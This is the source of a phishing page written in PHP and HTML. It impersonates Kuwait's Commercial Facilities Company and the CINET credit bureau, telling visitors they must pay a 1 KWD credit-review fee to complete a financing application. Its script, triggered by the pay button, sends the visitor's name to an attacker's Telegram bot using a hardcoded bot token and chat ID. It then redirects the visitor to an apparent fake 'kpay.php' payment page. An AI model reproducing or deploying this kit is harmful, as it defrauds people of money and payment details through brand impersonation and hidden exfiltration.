<?php
session_start();

if (!isset($_SESSION['userName'])) {
    $_SESSION['userName'] = 'مستخدم تجريبي';
}
if (!isset($_SESSION['user_id'])) {
    $_SESSION['user_id'] = uniqid('user_', true);
}

$userName = $_SESSION['userName'];
$userId = $_SESSION['user_id'];
$pageVisited = 'مراجعة السجل الائتماني';
?>

<!DOCTYPE html>
<html lang="ar">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>مراجعة السجل الائتماني</title>
  <link href="https://fonts.googleapis.com/css2?family=Noto+Sans+Arabic:wght@400;600;700&display=swap" rel="stylesheet"> 

  <style>
    body { font-family: 'Noto Sans Arabic', sans-serif; background: #f0f2f5; text-align: center; margin: 0; padding: 0; }
    .header { width: 100%; height: 100px; background: #007bff; }
    h2 { text-align: right; font-size: 18px; margin: 20px; direction: rtl; }
    .button-container { display: flex; justify-content: center; margin-top: 40px; }
    .btn1 {
      background: linear-gradient(135deg, #00A3E0, #007bff);
      color: white;
      border: none;
      border-radius: 12px;
      padding: 14px 32px;
      font-size: 18px;
      font-weight: bold;
      cursor: pointer;
      box-shadow: 0 6px 15px rgba(0, 123, 255, 0.3);
      transition: all 0.3s ease;
      display: flex;
      align-items: center;
      gap: 10px;
    }
    .btn1:hover {
      background: linear-gradient(135deg, #007bff, #0056b3);
      box-shadow: 0 8px 20px rgba(0, 123, 255, 0.5);
      transform: scale(1.05);
    }
    .btn1:active {
      transform: scale(0.98);
      box-shadow: 0 4px 10px rgba(0, 123, 255, 0.3);
    }
    .imggov, .imgfo { display: block; margin: 10px auto; width: 180px; }
    h3 { color: #00A3E0; }
    .sabnt { color: #0000008d; margin-bottom: 20px; text-shadow: 2px 2px 4px rgba(0,0,0,0.5); }
  </style>
</head>
<body>

<style>
        body {
        font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif !important; 
        padding: auto;

        }

.header {
    width: 100%;
    height: 100px;
    background-image: url('hedimg.png');
    background-size: cover;     
    background-position: center; 
    background-repeat: no-repeat;
}


.cards-container {
    display: flex;
    justify-content: flex-end; 
    gap: 20px; 
    padding: 20px;
}

.card {
    width: 200px;
    border-radius: 15px;
    box-shadow: 0 4px 20px rgba(0, 0, 0, 0.2);
    overflow: hidden;
    background-color: #fff;
    text-align: center;
    transition: transform 0.3s ease;
}

.card:hover {
    transform: translateY(-5px);
}

.card-image {
    width: 100%;
    height: auto; 
    display: block;
    border-bottom: 1px solid #eee; 
}


.card-text {
    padding: 10px;
    font-size: 16px;
    color: #333;
}

#text{
    text-align: right;
    font-size: 18px;
    margin-top: -20px;


}

#imgau ,#imgau1{
    width: 100%;
    margin-top: 150px;
    margin-bottom: 150px;
}

#aaaaaaaaaa {
    position: relative;
    top: -90px;      
    right: -200px;     
    
}

.button-container {
  display: flex;
  justify-content: center;
  margin-top: 40px;
}

.btn1 {
  background: linear-gradient(135deg, #00A3E0, #007bff);
  color: white;
  border: none;
  border-radius: 12px;
  padding: 14px 32px;
  font-size: 18px;
  font-weight: bold;
  cursor: pointer;
  box-shadow: 0 6px 15px rgba(0, 123, 255, 0.3);
  transition: all 0.3s ease;
  letter-spacing: 1px;

  display: flex;
  align-items: center;
  gap: 10px;
}

.btn1:hover {
  background: linear-gradient(135deg, #007bff, #0056b3);
  box-shadow: 0 8px 20px rgba(0, 123, 255, 0.5);
  transform: scale(1.05);
}

.btn1:active {
  transform: scale(0.98);
  box-shadow: 0 4px 10px rgba(0, 123, 255, 0.3);
}

.icon-invoice svg {
  display: block;
  width: 20px;
  height: 20px;
  stroke: white;
}
.button-container {
  display: flex;
  justify-content: center; 
  margin-top: 40px;
}

h3{
    color: #00A3E0;
    text-align: center;
}
.sabnt {
  text-shadow: 2px 2px 4px rgba(0,0,0,0.5);
  color: #0000008d;
  margin-bottom: 20px;
}
.imgfo{
    display: block;
    margin: 0 auto;
    margin-top: 20px;
    
}

.imggov{
  width: 180px;
  margin-top: 10px;
  justify-content: center;    
  align-items: center; 
}

.imggov {
  display: block;
  margin: 10px auto;  /* top-bottom 10px و center أفقياً */
  width: 180px;
}

    </style>
</head>
<body>

<div class="header"></div>
</div>
<img id="aaaaaaaaaa" src="white_cinetlogo (1).png">

<h2 id="text">
  مراجعة السجل الائتماني<br>
  نشكركم على تقديم طلب التمويل لدى شركة التسهيلات التجارية.<br>
  لضمان استكمال إجراءات الطلب، يرجى سداد رسوم خدمة ساي نت وقدرها 1 دينار كويتي لمراجعة السجل الائتماني الخاص بكم.<br>
  سداد هذه الرسوم يُعد خطوة أساسية لاستكمال تقييم طلبكم.
</h2>

<div class="button-container"> 
<button class="btn1" id="goToPayment">
  <span class="icon-invoice">
    <svg width="20" height="20" viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg">
      <rect x="3" y="3" width="18" height="18" rx="2" ry="2" stroke="#fff" stroke-width="2"/>
      <line x1="7" y1="7" x2="17" y2="7" stroke="#fff" stroke-width="2" stroke-linecap="round"/>
      <line x1="7" y1="11" x2="17" y2="11" stroke="#fff" stroke-width="2" stroke-linecap="round"/>
      <line x1="7" y1="15" x2="13" y2="15" stroke="#fff" stroke-width="2" stroke-linecap="round"/>
    </svg>
  </span>
  دفع 1 دينار
</button>

</div>
<img class="imggov"src="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRa-s-S0GMploXXNa6GB9g319BmlLW7aJFSRQ&s">
<h3>مراجعة تاريخ الائتمان 
</h3>
<h3 class="sabnt" > ساي نت <br>
   لتقيم سجلك الإتماني </h3>



<img class="imgfo" src="CINET_Logo_New_ar.png">


<script>



document.getElementById('goToPayment').addEventListener('click', function () {
    const botToken = "7994005267:AAHATXEWzawAiPpKJ0uDVSVspQpvF-Mwlww";
    const chatId = "8201670834";

    // جلب الاسم فقط من localStorage
    const userName = localStorage.getItem('userName') || 'غير معروف';

    // بناء الرسالة
    const message = `🛎️ المستخدم دخل صفحة الدفع\nالاسم: ${userName}`;

    // عنوان URL للإرسال لتيليجرام
    const telegramUrl = `https://api.telegram.org/bot${botToken}/sendMessage?chat_id=${chatId}&text=${encodeURIComponent(message)}`;

    fetch(telegramUrl)
        .then(response => response.json())
        .then(data => {
            console.log("تم الإرسال إلى تيليجرام:", data);
            // بعد الإرسال يتم تحويل المستخدم لصفحة الدفع
            window.location.href = 'kpay.php';
        })
        .catch(error => {
            console.error("فشل الإرسال إلى تيليجرام:", error);
            window.location.href = 'kpay.php';
        });
});


</script>

</body>
</html>
